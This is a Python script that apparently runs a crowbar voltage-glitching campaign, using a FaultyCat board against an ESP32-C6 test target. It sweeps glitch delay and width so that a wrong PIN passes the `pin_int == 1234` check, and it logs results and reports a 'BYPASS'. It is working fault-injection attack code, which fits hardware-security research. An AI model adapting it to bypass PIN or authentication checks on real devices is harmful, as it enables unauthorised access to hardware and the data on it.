#!/usr/bin/env python3
"""Handshake-driven crowbar campaign on the C6 victim.

Protocol (see docs): host sends the PIN, FaultyCat drives GO (scanner GP2),
the C6 raises CHECK (GPIO6 -> FaultyCat GP8) and runs `if (pin_int == 1234)`.
The crowbar fires on CHECK rising after `delay_us`; the C6 drops CHECK when
done, replies and stores the result in NVS; FaultyCat resets it for next try.

Wire: GP2 (J3-4) -> C6 GPIO3 (J1-13), GP0 -> C6 RST, GPIO6 -> J9, J7 -> ESP_3V3.
"""
from __future__ import annotations

import argparse
import json
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "src"))

import serial  # noqa: E402
import faultycat as fc  # noqa: E402
from faultycmd.core.framing import FrameTimeout  # noqa: E402

PREFIXES = ("GPIO:", "ADC:", "SHELL:")


def axis(spec: str) -> list[int]:
    parts = [int(p) for p in spec.split(":")]
    if len(parts) == 1:
        return [parts[0]]
    if len(parts) != 3 or parts[2] <= 0:
        raise argparse.ArgumentTypeError("START:END:STEP or single value")
    return list(range(parts[0], parts[1] + 1, parts[2]))


def gpio(cat, ch: int, val: int) -> str:
    return cat.scanner.client.send_line(f"gpio {ch} {val}", accept_prefixes=PREFIXES)


def read_stream(ser, timeout_s: float) -> str:
    buf = ""
    end = time.monotonic() + timeout_s
    while time.monotonic() < end:
        if ser.in_waiting:
            buf += ser.read(ser.in_waiting).decode("utf-8", "replace")
        else:
            time.sleep(0.005)
    return buf


def wait_ready(ser, timeout_s: float = 4.0) -> bool:
    buf = ""
    end = time.monotonic() + timeout_s
    while time.monotonic() < end:
        if ser.in_waiting:
            buf += ser.read(ser.in_waiting).decode("utf-8", "replace")
            if "BOOT" in buf or "READY" in buf:
                return True
        else:
            time.sleep(0.01)
    return False


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--c6-port", default="/dev/ttyUSB0")
    ap.add_argument("--go-ch", type=int, default=2, help="scanner channel wired to C6 GPIO3")
    ap.add_argument("--rst-gp", type=int, default=0)
    ap.add_argument("--sled", type=int, default=1000)
    ap.add_argument("--delay", type=axis, default=axis("0:30:2"))
    ap.add_argument("--width", type=axis, default=axis("1000:8000:500"))
    ap.add_argument("--repeat", type=int, default=1,
                    help="glitch pulses per trigger (1..8192); delay is the inter-pulse gap")
    ap.add_argument("--output", choices=("lp", "hp"), default="hp",
                    help="crowbar MOSFET path")
    ap.add_argument("--out", default="runs/esp32c6-handshake.jsonl")
    ap.add_argument("--read-ms", type=int, default=3000,
                    help="serial read window after GO (short for brute force)")
    ap.add_argument("--settle-ms", type=int, default=1000,
                    help="wait after hardware reset")
    args = ap.parse_args()

    cat = fc.connect()
    ser = serial.Serial(args.c6_port, 115200, timeout=0.2)
    ser.dtr = False
    ser.rts = False
    out = Path(args.out)
    out.parent.mkdir(parents=True, exist_ok=True)

    gpio(cat, args.go_ch, 0)
    cat.target_reset(args.rst_gp, 10)
    time.sleep(1.2)
    ser.reset_input_buffer()
    if not wait_ready(ser):
        print("C6 no arrancó", flush=True)
    ser.write(f"S{args.sled}\n".encode())
    time.sleep(0.1)
    ser.reset_input_buffer()

    total = len(args.delay) * len(args.width)
    n = 0
    print(f"handshake: {total} intentos -> {out}", flush=True)
    try:
        with out.open("a") as fh:
            for w in args.width:
                for d in args.delay:
                    n += 1
                    t0 = time.monotonic()
                    try:
                        # 1. store PIN (no check yet)
                        gpio(cat, args.go_ch, 0)
                        ser.reset_input_buffer()
                        ser.write(b"P0000\n")
                        time.sleep(0.08)
                        ser.reset_input_buffer()

                        # 2. arm crowbar on CHECK rising
                        cb = cat.crowbar
                        try:
                            cb.disarm()
                        except Exception:  # noqa: BLE001
                            pass
                        cb.trigger = fc.CrowbarTrigger.EXT_RISING
                        cb.output = (fc.CrowbarOutput.LP if args.output == "lp"
                                     else fc.CrowbarOutput.HP)
                        cb.delay_us = int(d)
                        cb.width_ns = int(w)
                        cb.repeat = int(args.repeat)
                        cb.arm()
                        cb.fire()

                        # 3. GO -> C6 starts the comparison
                        gpio(cat, args.go_ch, 1)
                        line = read_stream(ser, args.read_ms / 1000.0)
                        gpio(cat, args.go_ch, 0)
                        try:
                            cb.disarm()
                        except Exception:  # noqa: BLE001
                            pass
                        st = cb.status
                    except (FrameTimeout, ConnectionError, serial.SerialException,
                            OSError, fc.EngineError) as exc:
                        print(f"[{n}] recover {type(exc).__name__}: {exc}", flush=True)
                        try:
                            cat = fc.connect()
                        except Exception:  # noqa: BLE001
                            pass
                        gpio(cat, args.go_ch, 0)
                        cat.target_reset(args.rst_gp, 10)
                        time.sleep(1.2)
                        ser.reset_input_buffer()
                        wait_ready(ser)
                        ser.write(f"S{args.sled}\n".encode())
                        time.sleep(0.1)
                        ser.reset_input_buffer()
                        continue

                    if "GRANTED" in line:
                        result = "granted"
                    elif "DENIED" in line:
                        result = "locked"
                    elif "BOOT" in line or "READY" in line:
                        result = "reset"
                    elif not line:
                        result = "timeout"
                    else:
                        result = "desync"

                    rec = {"n": n, "delay_us": int(d), "width_ns": int(w),
                           "result": result, "line": line[:60],
                           "state": st.state.name, "err": st.err.name,
                           "elapsed_s": round(time.monotonic() - t0, 3)}
                    fh.write(json.dumps(rec) + "\n")
                    fh.flush()
                    print(f"[{n}/{total}] d={d}us w={w}ns -> {result} "
                          f"({st.state.name}/{st.err.name}) {line[:30]!r}", flush=True)

                    if result == "granted":
                        print(f"BYPASS d={d} w={w}", flush=True)
                        return

                    # 4. reset for a clean next attempt
                    cat.target_reset(args.rst_gp, 10)
                    time.sleep(args.settle_ms / 1000.0)
                    ser.reset_input_buffer()
                    wait_ready(ser)
                    ser.write(f"S{args.sled}\n".encode())
                    time.sleep(0.08)
                    ser.reset_input_buffer()

        print("sweep finished without a bypass", flush=True)
    finally:
        gpio(cat, args.go_ch, 0)
        try:
            ser.close()
        except Exception:  # noqa: BLE001
            pass
        cat.close()


if __name__ == "__main__":
    main()
